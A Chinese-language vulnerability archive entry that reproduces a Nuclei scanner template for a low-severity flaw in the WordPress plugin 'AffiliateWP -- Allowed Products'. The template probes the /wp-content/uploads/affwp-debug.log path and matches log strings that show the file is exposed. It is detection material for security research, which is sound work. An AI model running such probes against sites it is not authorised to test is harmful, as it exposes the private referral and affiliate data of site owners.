---
title: 'wordpress-affiliatewp-log: WordPress Plugin "AffiliateWP -- Allowed Products" Log Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: wordpress-affiliatewp-log
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-affiliatewp-log.yaml
biupoc_url: https://poc.biu.life/ti/9G_tBwKCTFNCgB8lTJULwsnafLYr13ABcSscJLUN-2OJI-5CXwcHygvKDkxkgWxqlsh-D0MGjm2gJg4Xzdlm4LgEhoF1gA_T9-3Z2aXHJYt1WxcMKpg__s2bGXJ2vBHAypw3VRDWbg
references:
- https://github.com/ping-0day/templates/blob/main/wordpress-affiliatewp-log.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_affiliatewp_log/
- https://s4e.io/tools/wordpress-plugin-affiliatewp-allowed-products-information-disclosure
- https://affiliatewp.com/addons/allowed-products/
---

# wordpress-affiliatewp-log: WordPress Plugin "AffiliateWP -- Allowed Products" Log Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9G_tBwKCTFNCgB8lTJULwsnafLYr13ABcSscJLUN-2OJI-5CXwcHygvKDkxkgWxqlsh-D0MGjm2gJg4Xzdlm4LgEhoF1gA_T9-3Z2aXHJYt1WxcMKpg__s2bGXJ2vBHAypw3VRDWbg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wordpress-affiliatewp-log
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Exposed debug log in AffiliateWP Wordpress Plugin

## PoC

```yaml
id: wordpress-affiliatewp-log

info:
  name: WordPress Plugin "AffiliateWP -- Allowed Products" Log Disclosure
  author: dhiyaneshDK
  severity: low
  description: Exposed debug log in AffiliateWP Wordpress Plugin
  metadata:
    max-request: 1
  tags: wordpress,log,plugin,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/uploads/affwp-debug.log'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'Referral could not be retrieved'
          - 'Affiliate CSV'

      - type: word
        words:
          - 'text/plain'
        part: header

      - type: status
        status:
          - 200
# digest: 4a0a004730450220495c4c7576c578b12a44dca3eaff6663d6ba2a01298e5f8a47381189d6619cab022100d02003a8a316cd3d6ca21502e8dbff5ed3b827deae8f014579a94fff123b6c83:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-affiliatewp-log-wordpress-plugin-affiliatewp-allowed-products-log-disclosure.yaml`](../../pocs/2025/2025_wordpress-affiliatewp-log-wordpress-plugin-affiliatewp-allowed-products-log-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-affiliatewp-log.yaml
- https://github.com/ping-0day/templates/blob/main/wordpress-affiliatewp-log.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/wordpress_affiliatewp_log/
- https://s4e.io/tools/wordpress-plugin-affiliatewp-allowed-products-information-disclosure
- https://affiliatewp.com/addons/allowed-products/
